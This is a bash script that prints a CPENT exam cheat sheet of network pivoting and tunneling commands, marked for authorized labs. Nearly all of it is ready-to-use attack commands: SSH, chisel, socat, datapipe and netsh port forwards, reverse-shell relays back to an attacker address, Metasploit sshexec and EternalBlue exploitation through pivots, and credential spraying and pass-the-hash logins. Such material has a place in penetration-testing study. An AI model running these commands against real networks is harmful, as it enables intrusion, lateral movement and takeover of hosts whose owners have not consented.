#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - Master Pivoting & Tunneling Reference
#
# Usage:
#   ./pivot_helper.sh [section]
#
# Sections: ssh | chisel | socat | datapipe | netsh |
#           meterpreter | double | proxychains | all
#
# Prints ready-to-use pivoting commands for the CPENT exam.
# Replace placeholder IPs with your actual range addressing.
# Authorized lab/assessment environments only.
# ============================================================

set -u

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
BLUE='\033[0;34m'; RED='\033[0;31m'; NC='\033[0m'

banner() {
    echo -e "${CYAN}"
    echo "============================================================"
    echo "          CPENT PIVOTING & TUNNELING REFERENCE"
    echo "============================================================"
    echo -e "${NC}"
}

section() { echo -e "\n${GREEN}═══ $1 ═══${NC}\n"; }
cmd()     { echo -e "  ${YELLOW}\$ ${NC}$1"; }
note()    { echo -e "  ${BLUE}[*]${NC} $1"; }
warn()    { echo -e "  ${RED}[!]${NC} $1"; }

# ------------------------------------------------------------
# Placeholder IPs (substitute your range)
# ------------------------------------------------------------
# ATTACKER: 10.10.14.2
# PIVOT-1:  10.10.10.10 (eth0) / 172.16.20.10 (eth1)
# INTERNAL: 172.16.20.0/24  (TARGET1: 172.16.20.20, DC: 172.16.20.5)
# PIVOT-2:  172.16.20.20 / 172.16.30.20
# DEEP:     172.16.30.0/24  (TARGET2: 172.16.30.30)
# ------------------------------------------------------------

show_ssh() {
    section "SSH PORT FORWARDING (-L / -R / -D / -J)"

    note "LOCAL FORWARD (-L) — port on YOUR box tunnels through PIVOT to internal target"
    cmd "ssh -N -L 4445:172.16.20.20:445 user@10.10.10.10"
    note "  → 127.0.0.1:4445 reaches 172.16.20.20:445"
    cmd "ssh -N -L 8080:172.16.20.20:80 -L 33389:172.16.20.20:3389 user@10.10.10.10"
    note "  → Multiple ports at once"
    echo
    cmd "crackmapexec smb 127.0.0.1 --port 4445 -u admin -p 'Passw0rd!'"
    cmd "xfreerdp /v:127.0.0.1:33389 /u:admin /p:'Passw0rd!'"
    echo

    note "DYNAMIC FORWARD (-D) — SOCKS proxy to ANY host/port the pivot can reach"
    cmd "ssh -fN -D 1080 user@10.10.10.10"
    note "  → 127.0.0.1:1080 is now a SOCKS5 proxy"
    cmd "proxychains nmap -sT -Pn -p 445,3389,80 172.16.20.20"
    cmd "proxychains crackmapexec smb 172.16.20.0/24 -u admin -p 'Passw0rd!'"
    cmd "proxychains evil-winrm -i 172.16.20.20 -u administrator -H <NTLM>"
    echo

    note "REMOTE FORWARD (-R) — port on PIVOT tunnels back to YOUR box"
    note "  Use when pivot can reach you but internal hosts can't"
    cmd "ssh -N -R 4444:127.0.0.1:4444 user@10.10.10.10"
    note "  → Internal host connects to PIVOT:4444 → forwards to attacker:4444"
    cmd "ssh -R 1080 user@10.10.10.10"
    note "  → Reverse SOCKS on the pivot (newer OpenSSH)"
    echo

    note "PROXYJUMP (-J) — chain through multiple pivots"
    cmd "ssh -J user@PIVOT1 user@PIVOT2"
    cmd "ssh -J user@PIVOT1 -D 1081 user@PIVOT2"
    note "  → SOCKS through two hops for double pivot"
    echo

    warn "FLAGS: -N (no shell) -f (background) -C (compress)"
    warn "Use -i <key> if you have a looted SSH key"
}

show_chisel() {
    section "CHISEL (HTTP(S) tunneling — when SSH is not available)"

    note "LOCAL MODE (chisel server ON the pivot)"
    cmd "# PIVOT:    chisel server -p 443"
    cmd "# ATTACKER: chisel client 10.10.10.10:443 4445:172.16.20.20:445"
    note "  → 127.0.0.1:4445 reaches internal target:445"
    echo

    note "LOCAL MODE SOCKS"
    cmd "# PIVOT:    chisel server -p 12345"
    cmd "# ATTACKER: chisel client 10.10.10.10:12345 socks"
    echo

    note "REVERSE MODE (chisel server ON YOUR box — best through NAT)"
    cmd "# ATTACKER: chisel server -p 443 --reverse"
    cmd "# PIVOT:    chisel client 10.10.14.2:443 R:445:172.16.20.20:445"
    note "  → attacker 127.0.0.1:445 reaches internal target:445"
    echo
    cmd "# ATTACKER: chisel server -p 443 --reverse"
    cmd "# PIVOT:    chisel client 10.10.14.2:443 R:8080:172.16.20.20:80"
    echo

    note "REVERSE SOCKS (most reliable whole-network pivot)"
    cmd "# ATTACKER: chisel server -p 12345 --reverse"
    cmd "# PIVOT:    chisel client 10.10.14.2:12345 R:socks"
    note "  → attacker 127.0.0.1:1080 is SOCKS5 to the internal network"
    cmd "proxychains nmap -sT -Pn 172.16.20.0/24"
    echo

    warn "Chisel R:socks is often the MOST RELIABLE pivot on the CPENT exam"
}

show_socat() {
    section "SOCAT (TCP + UDP forwarding)"

    note "TCP FORWARD"
    cmd "socat TCP-LISTEN:80,fork TCP:172.16.20.20:80"
    cmd "socat TCP-LISTEN:445,fork TCP:172.16.20.20:445"
    echo

    note "UDP FORWARD (critical for SNMP, DNS)"
    cmd "socat UDP-RECVFROM:161,fork UDP-SENDTO:172.16.20.20:161    # SNMP"
    cmd "socat UDP-RECVFROM:53,fork  UDP-SENDTO:172.16.20.20:53     # DNS"
    echo

    note "REVERSE SHELL RELAY"
    cmd "socat TCP-LISTEN:4444,fork TCP:10.10.14.2:4444"
    note "  → Internal host connects to PIVOT:4444 → forwards to attacker"
}

show_datapipe() {
    section "DATAPIPE (tiny single-purpose TCP forwarder)"

    note "Compile: gcc datapipe.c -o datapipe"
    echo
    cmd "./datapipe 0.0.0.0 445  172.16.20.20 445    # relay SMB"
    cmd "./datapipe 0.0.0.0 135  172.16.20.20 135    # relay RPC"
    cmd "./datapipe 0.0.0.0 4444 10.10.14.2   4444   # relay reverse shell back"
    echo

    note "WORKED EXAMPLE — MS17-010 over datapipe:"
    cmd "# ON PIVOT:  ./datapipe 0.0.0.0 445 172.16.20.20 445"
    cmd "# ON PIVOT:  ./datapipe 0.0.0.0 135 172.16.20.20 135"
    cmd "# ATTACKER:  msfconsole -q"
    cmd "#   use exploit/windows/smb/ms17_010_eternalblue"
    cmd "#   set RHOSTS 10.10.10.10    # pivot relays to 172.16.20.20"
    cmd "#   set LHOST  10.10.14.2"
    cmd "#   check ; exploit"
}

show_netsh() {
    section "NETSH PORTPROXY (Windows built-in — no install needed)"

    note "Requires local admin on the Windows pivot"
    echo
    cmd "netsh interface portproxy add    v4tov4 listenport=8888 connectaddress=172.16.20.20 connectport=80"
    cmd "netsh interface portproxy show   v4tov4"
    cmd "netsh interface portproxy delete v4tov4 listenport=8888"
    echo
    note "Reach it: http://<pivot-ip>:8888 → 172.16.20.20:80"
    echo

    note "MULTI-PORT FORWARD"
    cmd "netsh interface portproxy add v4tov4 listenport=4445 connectaddress=172.16.20.20 connectport=445"
    cmd "netsh interface portproxy add v4tov4 listenport=33389 connectaddress=172.16.20.20 connectport=3389"
    echo

    note "FIREWALL RULE (if needed)"
    cmd "netsh advfirewall firewall add rule name=\"pivot\" dir=in action=allow protocol=tcp localport=8888"
}

show_meterpreter() {
    section "METERPRETER PIVOTING (autoroute + portfwd + SOCKS)"

    note "GET A SESSION ON THE PIVOT FIRST"
    cmd "msfconsole -q"
    cmd "use exploit/multi/ssh/sshexec"
    cmd "set LHOST 10.10.14.2 ; set RHOSTS 10.10.10.10"
    cmd "set USERNAME user ; set PASSWORD 'Passw0rd!'"
    cmd "exploit"
    echo

    note "DISCOVER INTERNAL SUBNETS"
    cmd "run get_local_subnets"
    echo

    note "AUTOROUTE (route MSF framework through the session)"
    cmd "run post/multi/manage/autoroute         # auto-add all subnets"
    cmd "run autoroute -s 172.16.20.0/24         # or explicit"
    cmd "run autoroute -p                        # print routing table"
    cmd "background"
    echo

    note "SOCKS PROXY (for non-MSF tools)"
    cmd "use auxiliary/server/socks_proxy"
    cmd "set VERSION 5 ; set SRVPORT 1080 ; run"
    note "  → proxychains.conf: socks5 127.0.0.1 1080"
    echo

    note "SINGLE-PORT FORWARD"
    cmd "portfwd add -l 3389 -p 3389 -r 172.16.20.20"
    cmd "# then: xfreerdp /v:127.0.0.1:3389 /u:admin /p:'Passw0rd!'"
    echo

    note "EXPLOIT INTERNAL HOST THROUGH THE ROUTE"
    cmd "use exploit/windows/smb/ms17_010_eternalblue"
    cmd "set RHOSTS 172.16.20.20         # reachable via autoroute"
    cmd "set LHOST  172.16.20.10         # pivot's INTERNAL NIC"
    cmd "check ; exploit"
    echo

    warn "LHOST OVER A PIVOT: set it to the pivot's INTERNAL interface"
    warn "  or use a BIND payload or remote-forwarded port"
}

show_double() {
    section "DOUBLE PIVOT (reach tier-3 through two hops)"

    note "TOPOLOGY: ATTACKER → PIVOT-1 → PIVOT-2 → DEEP (172.16.30.0/24)"
    echo

    note "METHOD 1: METERPRETER (cleanest)"
    cmd "# Session 1 on PIVOT-1: autoroute 172.16.20.0/24"
    cmd "# Exploit PIVOT-2 (172.16.20.20) through that route → Session 2"
    cmd "run autoroute -s 172.16.30.0/24     # via session 2"
    cmd "# Refresh/restart SOCKS → proxychains now reaches 172.16.30.0/24"
    cmd "proxychains nmap -sT -Pn 172.16.30.30"
    echo

    note "METHOD 2: CHISEL CHAINING"
    cmd "# ATTACKER: chisel server -p 443 --reverse"
    cmd "# PIVOT-1:  chisel client 10.10.14.2:443 R:socks"
    cmd "#   → SOCKS on 127.0.0.1:1080 reaches 172.16.20.0/24"
    cmd "# PIVOT-2:  chisel server -p 9001"
    cmd "#   (from PIVOT-1): chisel client 172.16.20.20:9001 R:1081:socks"
    cmd "#   → chain proxychains: socks5 127.0.0.1 1080 + socks5 127.0.0.1 1081"
    echo

    note "METHOD 3: SSH PROXYJUMP"
    cmd "ssh -J user@PIVOT1 user@PIVOT2"
    cmd "ssh -J user@PIVOT1 -D 1081 user@PIVOT2"
    note "  → SOCKS on 1081 reaches tier-3 through both pivots"
    echo

    note "METHOD 4: NESTED SSH LOCAL FORWARDS"
    cmd "ssh -L 2222:172.16.20.20:22 user@10.10.10.10    # forward SSH to PIVOT-2"
    cmd "ssh -L 33389:172.16.30.30:3389 -p 2222 user@127.0.0.1  # forward RDP through"
    echo

    note "REMOTE FORWARD FOR DEEP CALLBACK"
    cmd "ssh -R 4444:127.0.0.1:4444 user@172.16.20.20"
    note "  → Tier-3 shell to PIVOT-2:4444 → attacker:4444"
    echo

    warn "REFLEX: foothold → find next NIC (ip a) → route/SOCKS → enumerate → compromise → repeat"
    warn "Maintain the 'host → segments it reaches' network map"
}

show_proxychains() {
    section "PROXYCHAINS SETUP & RELIABILITY"

    note "CONFIG FILE: /etc/proxychains4.conf"
    echo
    echo "  # Single hop:"
    echo "  strict_chain"
    echo "  proxy_dns"
    echo "  [ProxyList]"
    echo "  socks5 127.0.0.1 1080"
    echo
    echo "  # Double pivot (two SOCKS):"
    echo "  dynamic_chain"
    echo "  proxy_dns"
    echo "  [ProxyList]"
    echo "  socks5 127.0.0.1 1080"
    echo "  socks5 127.0.0.1 1081"
    echo

    warn "CRITICAL RELIABILITY TIPS:"
    warn "  1. nmap over SOCKS MUST use: -sT -Pn  (no SYN scan, no ping)"
    warn "  2. Prefer reverse SOCKS (chisel R:socks) through egress-filtered ranges"
    warn "  3. Set LHOST to pivot's INTERNAL NIC for reverse shell callbacks"
    warn "  4. Test the tunnel first: proxychains curl -s http://172.16.20.20"
    warn "  5. One tool per SOCKS hop can be slow — use impacket directly over SOCKS"
    warn "  6. If 'nothing's up' over a pivot → you probably forgot -sT -Pn"
}

usage() {
    banner
    echo "Usage: $0 [section]"
    echo
    echo "Sections:"
    echo "  ssh          SSH port forwarding (-L/-R/-D/-J)"
    echo "  chisel       Chisel local/remote/reverse SOCKS"
    echo "  socat        Socat TCP/UDP forwarding"
    echo "  datapipe     Datapipe TCP forwarder"
    echo "  netsh        Windows netsh portproxy"
    echo "  meterpreter  Meterpreter autoroute/portfwd/SOCKS"
    echo "  double       Double pivot techniques"
    echo "  proxychains  Proxychains config & reliability"
    echo "  all          Print everything"
    echo
}

main() {
    banner
    case "${1:-all}" in
        ssh)          show_ssh ;;
        chisel)       show_chisel ;;
        socat)        show_socat ;;
        datapipe)     show_datapipe ;;
        netsh)        show_netsh ;;
        meterpreter)  show_meterpreter ;;
        double)       show_double ;;
        proxychains)  show_proxychains ;;
        all)
            show_ssh
            show_chisel
            show_socat
            show_datapipe
            show_netsh
            show_meterpreter
            show_double
            show_proxychains
            ;;
        *)
            usage
            exit 1
            ;;
    esac
}

main "$@"
